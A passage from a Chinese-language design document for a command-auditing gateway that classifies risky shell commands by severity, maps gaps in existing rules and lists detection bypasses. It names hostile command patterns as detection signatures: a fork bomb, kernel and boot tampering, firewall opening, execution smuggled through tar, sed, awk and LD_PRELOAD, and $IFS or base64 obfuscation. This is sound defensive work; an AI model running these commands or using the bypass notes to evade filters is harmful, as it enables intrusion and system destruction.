- **现有覆盖**：`fork_bomb` 只覆盖经典 `:(){ :|:& };:` 写法，不覆盖改名变体与循环派发；其他均无。

### H11 内核、引导与信任库篡改

- **典型命令特征**：
  - 内核：`insmod /tmp/x.ko`、`modprobe` 加载非常规模块、`sysctl -w kernel.core_pattern=|/usr/local/bin/x`、`sysctl -w kernel.randomize_va_space=0`、`sysctl -w kernel.yama.ptrace_scope=0`、`echo c > /proc/sysrq-trigger`、`kexec -l` / `kexec -e`
  - 引导：`grub-install`、`update-grub`、`grub2-mkconfig`、`efibootmgr -c`、`update-initramfs` / `dracut`、修改 `/etc/default/grub` 的 `init=`、写 `/boot/grub/grub.cfg`、`bcdedit /set`
  - 信任链与认证：`update-ca-certificates` 添加自签 CA、写 `/usr/local/share/ca-certificates/*.crt`、`/etc/pki/ca-trust/source/anchors/`、`certutil -A`、覆盖 `/etc/ssl/certs`、修改 `/etc/hosts`、`/etc/resolv.conf`、`/etc/nsswitch.conf`、`/etc/pam.d/*`
- **可能影响**：内核级后门或持久化；通过 hosts / DNS 劫持、CA 信任劫持绕过认证；系统无法启动；`core_pattern` 管道可被用于写任意文件。
- **建议规则动作**：**拦截**（`core_pattern` 指向管道或程序、`sysrq-trigger`、`init=/bin/sh|bash` 写入引导配置、CA 信任库写入、直接写 `/etc/passwd`）；**人工确认**（修改安全相关 `sysctl`、grub / initramfs 更新、`insmod` 自写模块、hosts / resolv.conf / nsswitch / PAM 修改）；**告警**（常规 sysctl 调优、`update-ca-certificates` 正常更新）。
- **误报注意点**：系统调优（文件句柄、连接队列、`vm.swappiness`）、内核或驱动升级时自动执行 `update-grub` / initramfs、DHCP 或 NetworkManager 重写 `resolv.conf`、K8s 节点需要 `ip_forward=1`、企业证书下发、`update-alternatives` 切换版本。需结合参数值与目标环境，不能把 `sysctl -w` 或 `update-ca-certificates` 一概拦截。
- **现有覆盖**：无。

### H12 防火墙与安全策略放宽（补充现有 `firewall_flush`）

- **典型命令特征**：`iptables -P INPUT ACCEPT`、`iptables -I INPUT -j ACCEPT`、`iptables -A INPUT -p tcp --dport 22 -j ACCEPT`、`-s 0.0.0.0/0`、`nft add rule ... accept`、`firewall-cmd --add-port=3306/tcp --permanent`、`firewall-cmd --set-default-zone=trusted`、`ufw allow 22`、`ufw default allow`、`aws ec2 authorize-security-group-ingress --cidr 0.0.0.0/0`、云厂商安全组放行命令
- **可能影响**：管理端口、数据库端口暴露到公网；主机防火墙形同虚设；云安全组对全网开放。
- **建议规则动作**：**人工确认**（放行 22 / 3389 / 3306 / 6379 / 5432 / 9200 / 27017 等管理或数据端口、默认策略改 `ACCEPT`、默认 zone 设为 `trusted`、安全组 `0.0.0.0/0`）；**告警**（非敏感端口放行、`firewall-cmd --add-port`、`ufw allow <app>`）；只读查询（`iptables -L/-S`、`firewall-cmd --list-all`、`ufw status`）不告警。
- **误报注意点**：新服务上线开端口、临时排障、容器运行时自动写 iptables、监控采集端口；区分 `-A`（追加）与 `-F`（清空，现有已覆盖）、`-I`（插到最前，风险最高）。
- **现有覆盖**：`firewall_flush` 只覆盖清空 / 关闭防火墙与停用服务，不覆盖放行规则、默认策略、安全组与 SELinux / AppArmor 放宽。

---

## 5. 中（Medium）— 建议默认告警

### M1 软件包与依赖变更

- **典型命令特征**：`apt` / `yum` / `dnf` `install|remove|purge|autoremove`、`dpkg -i`、`rpm -ivh`、`pip install`（含 `--trusted-host`、非官方 `--index-url`、`git+https://`）、`npm install -g` / `npm i <git 地址>`、`yarn add`、`go install`、`cargo install`、`gem install`、`apk add`、`snap install`、`docker pull`（非常规仓库）、`helm repo add`、`add-apt-repository ppa:`、`apt-key add`、`npm config set registry`、`pip config set global.index-url`（换源）
- **可能影响**：供应链投毒（恶意包、被投毒的源）、版本漂移、依赖冲突、不受控软件进入生产、卸载关键包导致故障。
- **建议规则动作**：**告警**（常规安装 / 更新）；**人工确认**（非官方源、直接 URL 或 git 地址安装、添加第三方源或 GPG key、生产环境卸载或升级系统核心包）。
- **误报注意点**：日常运维、镜像构建、安全补丁、CI 缓存更新；安装绝大多数是正常操作，拦截会造成大量审批。
- **现有覆盖**：无。

### M2 配置漂移类变更

- **典型命令特征**：`sed -i` 批量编辑系统配置、`cp` 覆盖 `/etc` 配置、`chmod -R` / `chown -R` 业务目录、向服务配置追加内容、`ln -sf` 覆盖、`nginx -s reload` 前替换配置、`systemctl daemon-reload`、`umask` 变更
- **可能影响**：配置漂移、权限放宽；配置语法错误导致重载失败、业务中断。
- **建议规则动作**：**告警**。
- **误报注意点**：发布与配置管理（Ansible、Salt、脚本化部署）的常态操作，只做审计；`sed -i` 的破坏性由目标文件决定，与 C5 / H11 等组合时再升级。
- **现有覆盖**：`chmod_chown_root` 只覆盖根目录 777 与 `chown -R /`，不覆盖业务目录递归改权限。

### M3 通过合法工具隐式执行

- **典型命令特征**：`find ... -exec sh -c '...' {} \;`、`find ... -exec bash -c`、`xargs sh -c`、`xargs -0 bash -c`、`awk 'BEGIN{system("...")}'`、`awk '{print | "sh"}'`、GNU sed `e` 命令（`sed 's/.*/id/e'`、`sed 'e cmd'`）、`tar --checkpoint=1 --checkpoint-action=exec=/tmp/x`、`tar --use-compress-program='sh -c ...'`、`git clone --upload-pack='sh -c ...'`、`git -c core.sshCommand=...`、`zip -TT 'cmd'`、`LD_PRELOAD=... <cmd>`、`PATH=/tmp:$PATH`、`watch '...'`
- **可能影响**：合法工具成为代码执行载体，绕过基于关键字的规则。
- **建议规则动作**：**告警**（一般 `find -exec sh`、`xargs sh -c`、无网络与解码特征的 `python -c`）；**人工确认或拦截**（`tar --checkpoint-action=exec`、`--use-compress-program` 指向 shell、`sed` 的 `e` 命令、`awk` 的 `system` / 管道到 shell 且结合下载、解码、网络特征、`LD_PRELOAD`、`--upload-pack`）。
- **误报注意点**：批量运维与构建脚本常用 `find -exec sh`、`awk system`、`xargs sh -c`；关键在命令体中是否含 `curl/wget`、base64、`/dev/tcp`、`chmod +x`、`eval`。`strace`、`timeout`、`nohup`、`setsid`、`nice` 属于常规包装，应剥离后再看内层命令。
- **现有覆盖**：无。

### M4 批量、循环与并行（风险放大）

- **典型命令特征**：`for i in $(seq ...); do <危险命令>; done`、`while read h; do ssh $h '<cmd>'; done < hosts`、`cat hosts | xargs -I{} ssh {} '...'`、`seq 1 10 | xargs -P 10 -I{} curl ...`、`parallel`、`pssh` / `clush` / `pdsh`、`ansible all -m shell -a '...'`、`find / -delete`、`xargs rm -f`
- **可能影响**：单点误操作被放大为批量事故；高并发请求打垮下游。
- **建议规则动作**：**告警**（循环 / 批量本身）；当循环体内含 C / H 级操作时，按内层最高风险动作处理（升级为审批或拦截）。
- **误报注意点**：批量巡检、批量清理临时文件、批量重启都是正常运维；不宜单独拦截循环结构。
- **现有覆盖**：无。

### M5 账号与组日常管理

- **典型命令特征**：`useradd` / `adduser`、`usermod`（非特权组）、`groupadd` / `groupmod` / `gpasswd`、`passwd <user>`、`chage -M|-E`、`faillock --unlock`、`pam_tally2 -u <user> -r`、`vipw -s`
- **可能影响**：账号生命周期失控、弱口令、离职人员残留可登录账号、权限蔓延。
- **建议规则动作**：**告警**（普通增改与口令重置）；**人工确认**（新增可登录 Shell 账号、加入特权组、设置弱口令或空口令、批量创建）。
- **误报注意点**：正常的入职 / 离职与权限调整、脚本化创建部署账号；与 C6 的 UID 0 后门区分。
- **现有覆盖**：`account_privilege` 只覆盖 `userdel`、`groupdel`、`passwd root`、`visudo`、`chpasswd`、`usermod` 加入 sudo / wheel / root 组。

---

## 6. 低（Low）— 仅告警 / 审计观察

### L1 只读侦察与信息枚举

- **典型命令特征**：`whoami`、`id`、`hostname`、`uname -a`、`cat /etc/os-release`、`cat /etc/passwd`（只读）、`ps aux`、`netstat -tunlp` / `ss -tunlp`、`ip a` / `ifconfig`、`arp -a`、`df -h`、`free -m`、`env`、`crontab -l`、`systemctl list-units`、`ls -la /`、`ls /root`、`find / -perm -4000 -type f`（SUID 枚举）、`getcap -r /`、`cat ~/.bash_history`、`history`、`last` / `w` / `who`、`docker ps`、`kubectl get pods -A`、`curl -s http://169.254.169.254/latest/meta-data/`（云元数据探测）
- **可能影响**：攻击链前期的信息搜集（系统版本、网络拓扑、账号、SUID、历史命令）；单独看几乎都是正常巡检或排障。
- **建议规则动作**：**仅告警 / 审计观察**，建议以聚合方式（同一会话或令牌短时间内连续多条枚举、云元数据地址探测）提示，不逐条告警，不阻断。
- **误报注意点**：监控 Agent、巡检脚本、排障命令大量使用；逐条告警会淹没日志。云元数据地址访问可单独作为较高关注信号。
- **现有覆盖**：无。

### L2 上下文与元数据信号（非命令级）

- **典型特征**：新令牌首次执行；非工作时间（夜间、节假日）执行；同一令牌短时间高频调用；命令长度异常（超长单行或大量 base64 字符）；对同一主机短时间内重复尝试被拦截的命令；用户填写的 `justification` 为空或与命令无关。
- **可能影响**：被盗令牌、自动化滥用、绕过人工审查；单看命令可能完全正常。
- **建议规则动作**：**告警**，或作为风险加权项提升既有规则的处置等级（如"告警 → 人工确认"）。
- **误报注意点**：值班、批处理任务、CI 定时任务在夜间运行；新令牌首次使用可能只是接入测试。需按令牌 / 主机建立基线并允许标注自动任务。
- **现有覆盖**：无。

---

## 7. 与现有 14 条内置规则的差距对照

| 现有规则 | 现有等级 / 动作 | 差距与补充建议 |
| --- | --- | --- |
| `rm_rf_system_root` | 严重 / 审批 | 仅根与系统目录；补业务数据目录（`/data`、`/opt`、`/srv`、`/var/lib/*`）、`find -delete`、`rsync --delete`、`truncate` / `shred`、分区与 LVM（H5） |
| `mkfs` | 严重 / 审批 | 可补 `wipefs` 变体（已含）、`zpool destroy`、`parted`、`mdadm`（H5） |
| `dd_disk` | 严重 / 审批 | 可补 `busybox dd`、`pv` / `cat` 直接写块设备（H5、H10） |
| `redirect_block_device` | 严重 / 审批 | 可补 `tee /dev/sdX`、`cp img /dev/sdX`、`cat img > /dev/nvme0n1`（H5） |
| `power` | 严重 / 审批 | 大体保持，补 `kexec` 重启、容器内 `systemctl reboot`（由 H4 / H11 覆盖） |
| `fork_bomb` | 严重 / 审批 | 补改名变体与 `while true ... &`、`/dev/shm` 写满、`stress-ng`（H10） |
| `kill_all` | 高 / 审批 | 补 `pkill -9 -f '.*'`、`kill -9 -1` 的 `sudo` 包装、`killall5`、批量 `pkill -f java`（H6） |
| `pipe_shell` | 高 / 审批 | 只覆盖 `curl|wget` 单条管线；补落地后执行、`source <(...)`、`eval`、解释器内联下载、Windows `irm|iex` / `certutil`（C1）；补编码执行（C2） |
| `chmod_chown_root` | 高 / 审批 | 仅根目录 777 与 `chown -R /`；补业务目录递归放宽、SUID / setgid、`setfacl`、`setcap`（H3、M2） |
| `firewall_flush` | 高 / 审批 | 仅清空 / 关闭；补放行规则、默认策略、安全组、SELinux / AppArmor 放宽（H12） |
| `account_privilege` | 高 / 审批 | 补 `docker` / `lxd` / `disk` / `shadow` 特权组、直接写 sudoers / `sudoers.d`、UID 0 账号、`useradd` 可登录账号（C6、H3、M5） |
| `critical_service_stop` | 高 / 审批 | 只列 sshd / 网络 / 防火墙 / 审计 / 日志；补数据库、业务服务、容器运行时、`pkill -f`、`compose down`、`scale --replicas=0`（H6） |
| `log_tamper` | 中 / 审批 | 覆盖过窄且等级偏低；补日志 / journal / `auditctl` / `setenforce 0` / `HISTFILE` / Windows 事件日志，建议升为 High 并考虑拦截（H9） |
| `crontab_wipe` | 中 / 审批 | 只覆盖清空；补新增持久化：cron 写入、systemd service / timer、rc.local、profile、`ld.so.preload`（C6） |

---

## 8. 检测难点与绕过面（供后续规则设计参考）

1. **包装与前缀剥离**：`sudo`、`env`、`nice`、`nohup`、`timeout`、`setsid`、`watch`、`xargs`、`busybox`、`command`、`exec`、绝对路径（`/bin/rm`）、`sh -c` 二级 shell。建议先做规范化再判定，避免 `sudo kill -9 -1`、`/bin/rm -rf /` 这类简单绕过。
2. **文本混淆**：`$IFS` / `${IFS}` 代替空格、变量拼接、引号拆分、反斜杠续行、通配符、`${PATH:0:1}`、`$(...)` 与反引号嵌套、`echo | base64 -d`、`xxd -r -p`、`rev`、heredoc。完全覆盖不现实，优先拦截"解码 → 解释器 / eval"这一确定性组合。
3. **跨命令链的顺序语义**：`curl -O` 无害、`chmod +x` 无害、`./x` 是常态，三者组合才是 C1。建议对命令分隔符（`;`、`&&`、`||`、换行）切分后做跨段组合判定，或在整条命令层面检测"下载源 + 赋权 + 执行"的共现。
4. **管道与重定向变体**：`|`、`|&`、`>`、`>>`、`tee`、`2>&1`；`| sh` 需覆盖 `| /bin/bash`、`| sudo -E bash -`、`| env bash`、`| dash`、`| xargs -0 bash`、`| busybox sh`。
5. **明确盲区**（规则无法覆盖，需在其他层面兜底）：
   - 脚本文件内部行为：`bash deploy.sh` 只看得到入口，看不到脚本内容；
   - 交互式 Shell 内的后续输入：网关只审一次性下发的 command；
   - 客户端直接用 `scp` / `sftp` / `rsync` 走独立协议的传输，不经过命令规则面；
   - 配置管理工具（Ansible / Salt 等）通过自身通道下发到目标机的执行；
   - 本地执行的 `ssh` 客户端会话（不是通过网关执行的命令）。
6. **动态生成内容**：命令中含 `$(...)`、变量、`cat <<EOF` 写入配置等，静态文本无法完整还原最终行为，需对最坏情况做保守判定或降级为审批。

---

## 9. 误报控制与灰度建议

1. **按环境与主机角色分级**：生产 / 核心环境用拦截与人工确认，测试 / 开发环境同一规则降为告警；数据库、跳板机、面向公网的 Web 主机适用更严格的等级。
2. **动作分层**：确定性高的入侵特征直接拦截（C3、C5、C6、C1 中的直接执行链）；有业务歧义的（下载、重启、容器、sudo、防火墙）先人工确认；日常高频的（包安装、配置修改、只读枚举）只告警。
3. **新规则先影子试运行**：以"仅告警"观察一段时间，统计命中样本与误报来源，再逐条升级为人工确认 / 拦截；避免一次性把大批运维操作送进审批队列。
4. **避免宽泛关键字进入默认拦截**：`rm`、`curl`、`wget`、`bash`、`sudo`、`/etc/passwd`、`docker`、`ssh` 这类词单独出现没有任何区分度，只应作为组合判定的一部分。
5. **白名单机制**：可信下载源（内部制品库 / 镜像源域名）、可信脚本哈希、已登记的部署公钥（C5）、维护窗口、按令牌标注自动化任务（可对特定规则降级，但需留痕）。
6. **把「告警」作为一等动作**：否则"只记录不阻断"只能用审批动作勉强替代，既制造审批疲劳，也丢失真正的低风险信号（L1 / L2 与 H 类的告警子场景）。
7. **规则可读性**：每条规则应能让审批人看懂"命中了什么、为什么要确认"，审批单中应展示命中片段（现有 `matched_text` 已具备）与建议的替代安全做法。

---

## 10. 建议落地优先级

**P0（优先补齐，覆盖最高风险缺口）**

1. C1 落地后执行链（补齐 `pipe_shell`）
2. C2 编码 / 混淆后执行（至少覆盖"解码 → 解释器 / eval"）
3. C3 反向 Shell
4. C5 SSH 访问控制持久化（`authorized_keys`、sshd 弱化）
5. C4 凭据批量收集 + H2 数据外传
6. C6 系统级持久化（cron / systemd / sudoers / SUID）
7. H9 审计与痕迹清理的覆盖扩展与等级提升

**P1（第二批，覆盖入侵链中段与运维高频风险）**

- H5 业务数据删除与存储破坏、H6 业务服务中断、H4 容器 / 集群高危、H7 横向移动、H8 隧道与端口转发、H10 资源耗尽、H11 内核与信任链、H12 防火墙放宽

**P2（告警与观察类）**

- M1 包与依赖、M2 配置漂移、M3 合法工具隐式执行、M4 批量循环、M5 账号管理、L1 只读枚举聚合、L2 上下文信号
